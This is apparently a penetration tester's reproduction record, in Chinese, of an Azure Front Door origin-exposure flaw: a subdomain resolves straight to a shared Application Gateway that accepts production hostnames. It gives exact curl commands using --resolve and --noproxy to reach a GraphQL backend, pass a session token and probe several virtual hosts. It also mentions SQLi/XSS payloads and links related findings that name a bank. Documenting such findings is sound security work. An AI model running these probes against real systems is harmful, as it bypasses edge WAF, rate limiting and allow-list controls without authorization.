# 复现记录：Azure Front Door 源站直连旁路（旁路子域 → 共享 Application Gateway）

## 结论
- 子域 `endpointeast.<TARGET>` 直接解析到共享 Azure Application Gateway v2 源站 `<ORIGIN_IP>`，**不经 Azure Front Door**。
- 该源站接受**生产 Host**：`endpoint1.<TARGET>` / `endpointvip.<TARGET>`，返回与经 Front Door 完全一致的后端响应（`x-source: bb`），且**不带** `x-azure-ref` / `x-cache`。
- 因此构成绕开 Front Door 边缘控制面（WAF、限流、IP 白名单、边缘策略）直打生产 Go API 后端的入口。
- 同一 AGW 还托管其他 vhost（IdP 登录站、前端站、consent-east 等），同一 IP 上形成统一的直连攻击面。

## 判据（三条件，缺一不可）
1. **无边缘头 + 有后端头**：直连响应没有 `x-azure-ref`、没有 `x-cache`，但有后端自有头 `x-source: bb`。
2. **对照走 FD 有边缘头**：同一请求经 DNS（解析到 Front Door 段）时响应头含 `x-azure-ref: 2026...`、`x-cache: CONFIG_NOCACHE`，正文一致。
3. **Host 命中多站点**：不同 Host 在源站上表现不同（GraphQL 200 / 302 到 IdP / 404 179B 默认后端），说明是 AGW 的多站点监听，而非单一默认后端。

## 原始请求 / 回显

### 1) 旁路子域直连源站（无 FD 头）
```
$ curl --noproxy '*' -sS -D - https://endpointeast.<TARGET>/
HTTP/2 404
content-length: 19
x-content-type-options: nosniff
x-source: bb
# 无 x-azure-ref、无 x-cache
```

### 2) 源站上跑着与生产相同的 GraphQL 后端
```
$ curl --noproxy '*' -sS https://endpointeast.<TARGET>/graphql \
    -H 'Content-Type: application/json' -d '{"query":"{__typename}"}'
{"data":{"__typename":"Query"}}
```

### 3) 源站接受生产主机名 endpoint1（Front Door 完全被绕过）
```
$ curl --noproxy '*' --resolve endpoint1.<TARGET>:443:<ORIGIN_IP> \
    https://endpoint1.<TARGET>/graphql \
    -H 'authorization: <REDACTED_SESSION_TOKEN>' \
    -H 'Content-Type: application/json' \
    -d '{"query":"{user{__typename}}"}'
HTTP/2 200
{"data":{"user":{"__typename":"User"}}}
```

### 4) 两条边缘路径并存对照
```
# 经 FD（正常 DNS，解析到 Front Door 段）
HTTP/2 200，头含 x-azure-ref: 2026...、x-cache: CONFIG_NOCACHE
# 直连 <ORIGIN_IP>
HTTP/2 200，无 x-azure-ref、无 x-cache
# 正文一致 → 源站未做 FD 来源校验
```

### 5) 同 IP 多 vhost
```
Host 未注册 / 裸 IP           -> 404 179B（AGW 默认后端）
Host gestionclaves.<TARGET>   -> 302 到 accounts.google.com（ASP.NET OIDC 登录站）
Host app.<TARGET> / consent-east.<TARGET> -> 各自业务页面
```

## 影响与边界
- **已证**：源站接受 2MB 请求体与 SQLi/XSS 载荷，行为与经 FD 一致；当前未观察到 FD 有额外拦截。
- 故本条定性为**低危暴露**（origin exposure），不是已证的"防护绕过"。
- 一旦 FD 侧上线/启用 WAF、限流、IP 白名单、边缘鉴权，此入口即可直接绕过上述控制，价值显著上升。
- 未验证的不要臆断：例如跨 vhost 的凭据复用、源站是否可写、是否有内部路由，需单独实测。

## 前置条件
- 目标在 Azure Front Door 后（有 `x-azure-ref` / `x-cache`）。
- 已知或枚举出一个直接解析到源站 AGW 公网 IP 的子域（旁路域名）。
- 请求需保持 SNI=真实域名（`--resolve` / `--connect-to`），Host 才能命中 AGW 多站点监听。
- 本机有代理时必须 `--noproxy '*'`。

## 失败/误判常见原因
- 未 `--noproxy '*'`：代理按 Host 二次分流，假 200 / 假 403（本类第一误报源）。
- 只改 Host 头但 URL 仍指向 FD 域名 → 仍打到 Front Door。
- 只打裸 IP 不带 Host → AGW 默认后端 404（179B），误判"不存在"。
- `--resolve` 时 SNI/目标 IP 不匹配，或用 `-k` 掩盖证书错误 → vhost 不命中。

## 关联条目
- 同源站具体信息泄露面：`brubank-business-payments-readiness-agw-host-bypass-info-lea`（business-payments /readiness）。
- 同源站 consent 服务：`brubank-consent-public-api-cors-any-origin-reflect`、`brubank-consent-confirmation-dni-customer-existence-oracle`。
- AGW WAF 关键字规则边界（阴性）：`azure-application-gateway-waf-关键字规则绕过边界-分号插入可过-waf-但-go-net`。